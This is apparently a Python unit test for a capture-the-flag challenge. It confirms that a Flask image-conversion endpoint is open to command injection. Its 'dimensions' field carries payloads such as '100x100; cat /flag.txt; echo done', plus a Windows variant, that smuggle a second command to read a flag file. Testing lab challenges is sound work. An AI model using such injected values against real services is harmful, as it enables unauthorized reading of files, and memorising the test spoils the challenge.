import sys
import os

TEST_FLAG = "CTF{test_cmdi_dynamic_445566}"
os.environ["FLAG"] = TEST_FLAG
sys.path.insert(0, os.path.dirname(__file__))

# Ecrit le flag dynamique de test dans flag.txt local pour le test Windows
local_flag = os.path.join(os.path.dirname(__file__), "flag.txt")
with open(local_flag, "w", encoding="utf-8") as f:
    f.write(TEST_FLAG + "\n")

import app

client = app.app.test_client()

r_std = client.post('/api/convert', json={
    'filename': 'avatar.png',
    'dimensions': '200x200',
    'quality': '90'
}).get_json()

assert r_std.get('success') is True, f"Standard conversion failed: {r_std}"
assert '200x200' in r_std.get('command_executed', '')

if os.name == 'nt':
    payload = f"100x100 & type {local_flag} & echo done"
else:
    payload = "100x100; cat /flag.txt; echo done"

r_inj = client.post('/api/convert', json={
    'filename': 'avatar.png',
    'dimensions': payload,
    'quality': '80'
}).get_json()

output = r_inj.get('output', '')
print("Command Injection Output:", output)
assert TEST_FLAG in output, f"Dynamic flag not found in injection output: {output}"

print("SUCCESS: Command Injection unit test verified perfectly!")
